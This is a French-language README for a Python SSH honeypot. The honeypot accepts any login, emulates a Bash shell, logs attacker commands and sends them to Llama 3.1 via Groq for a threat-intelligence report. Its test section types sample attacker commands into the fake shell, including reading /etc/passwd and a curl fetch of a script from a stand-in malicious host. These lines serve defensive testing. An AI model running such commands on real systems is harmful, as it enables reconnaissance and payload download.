Honeypot SSH Intelligent et Analyseur de Menaces par Intelligence Artificielle
Description du Projet
Ce projet consiste en la mise en place d'un Honeypot SSH (un serveur piège) développé en Python. Il simule un système d'exploitation Ubuntu vulnérable afin d'attirer des bots automatisés, des scripts automatisés ou des attaquants humains.

Le système fonctionne en plusieurs phases :

Écoute et Authentification : Le serveur écoute sur un port réseau spécifique (port 2222) et accepte toutes les tentatives d'authentification par mot de passe sans vérifier leur validité, afin d'inciter l'attaquant à poursuivre son intrusion.

Émulation de Shell : Une fois connecté, l'attaquant se retrouve face à un faux terminal interactif imitant une invite de commande Bash Linux standard. Toutes les frappes de touches et commandes saisies sont capturées en temps réel dans une variable de session.

Analyse comportementale automatisée : Dès que l'attaquant clôture sa session (commande exit ou déconnexion brute), le Honeypot extrait la liste des commandes exécutées et transmet l'ensemble du contexte à un modèle de langage (Llama 3.1 via l'API Groq).

Génération de Threat Intelligence : L'intelligence artificielle analyse la séquence d'actions et génère un rapport qualitatif pour l'équipe de sécurité (SOC) détaillant le type d'attaquant, son objectif probable, le niveau de risque et les mesures de correction recommandées.

Guide d'installation et d'exécution pas à pas
1. Création du dossier de travail
Bash
mkdir ~/honeypot-ia
cd ~/honeypot-ia
2. Installation des dépendances Python nécessaires
Bash
pip3 install paramiko groq --break-system-packages
3. Génération de la clé RSA pour le serveur SSH
Bash
ssh-keygen -t rsa -b 2048 -f server.key -N ""
4. Configuration du fichier d'exclusion Git
Bash
echo "server.key" > .gitignore
5. Exportation de la clé API Groq
Bash
export GROQ_API_KEY="gsk_VOTRE_CLE_GROQ_ICI"
6. Lancement du serveur Honeypot
Bash
python3 honeypot_ia.py
Simulation d'attaque et tests
1. Connexion SSH vers le Honeypot (depuis un second terminal)
Bash
ssh admin@127.0.0.1 -p 2222
2. Exécution de commandes de reconnaissance dans le faux shell
Bash
whoami
Bash
cat /etc/passwd
Bash
curl http://malicious-site.com/script.sh
Bash
exit
Publication sur GitHub
1. Configuration de l'identité Git
Bash
git config --global user.name "Cyros-code"
Bash
git config --global user.email "votre_email_github@exemple.com"
2. Initialisation et envoi du code sur le dépôt distant
Bash
git init
Bash
git add honeypot_ia.py .gitignore
Bash
git commit -m "Initial commit - Honeypot SSH Intelligent avec IA"
Bash
git branch -M main
Bash
git remote add origin https://github.com/Cyros-code/Honey-pot-ia-.git
Bash
git push -u origin main
